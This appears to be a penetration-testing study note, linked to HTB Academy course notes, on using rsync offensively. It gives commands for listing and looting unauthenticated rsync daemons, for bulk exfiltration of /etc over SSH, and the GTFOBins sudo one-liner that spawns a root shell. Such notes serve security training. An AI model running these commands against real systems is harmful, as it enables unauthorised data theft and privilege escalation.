# rsync

**Tags:** `#rsync` `#filetransfer` `#exfil` `#privesc` `#gtfobins`

Fast delta-transfer file sync tool. Two modes matter offensively: talking to a remote **rsync daemon** on TCP 873 (often unauthenticated — enumerate/download/upload modules), and running over **SSH** for stealthy bulk exfil. It's also a **GTFOBins privesc** binary — if you can run it via `sudo`, it spawns a root shell. Pre-installed on Kali and most Linux hosts.

**Source:** https://rsync.samba.org · **Install:** pre-installed (`rsync`)

```bash
# Enumerate + pull an unauthenticated daemon module
rsync rsync://<target>/                       # list modules
rsync -av --list-only rsync://<target>/<mod>/ # list contents
rsync -av rsync://<target>/<mod>/ ./loot/     # download

# Bulk exfil over SSH (delta transfer, resumable)
rsync -avz -e "ssh -i key" user@<target>:/etc ./etc-copy/

# GTFOBins sudo privesc → root shell
sudo rsync -e 'sh -c "sh 0<&2 1>&2"' 127.0.0.1:/dev/null
```

> [!note] **See also** — [[Services/File Xfer/Rsync|Rsync]] service note (daemon enumeration, anon read/write → SSH-key/webshell, module→path abuse); local-privesc context in [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc|Linux Priv Esc]].
> Also [[Class notes/HTB Academy/CPTS v2 (claude)/Attacking Common Services|Attacking Common Services]] (CPTS v2) — rsync module listing / download / upload.

> [!note] **See also** — [[Class notes/HTB Academy/CPTS v2 (claude)/Exploit & File Transfers|Exploit & File Transfers]]: rsync alongside scp/nc/SMB/HTTP in the full transfer matrix (download vs upload, by OS).

---

*Created: 2026-09-23*
*Updated: 2026-12-21*
*Model: claude-opus-4-8*
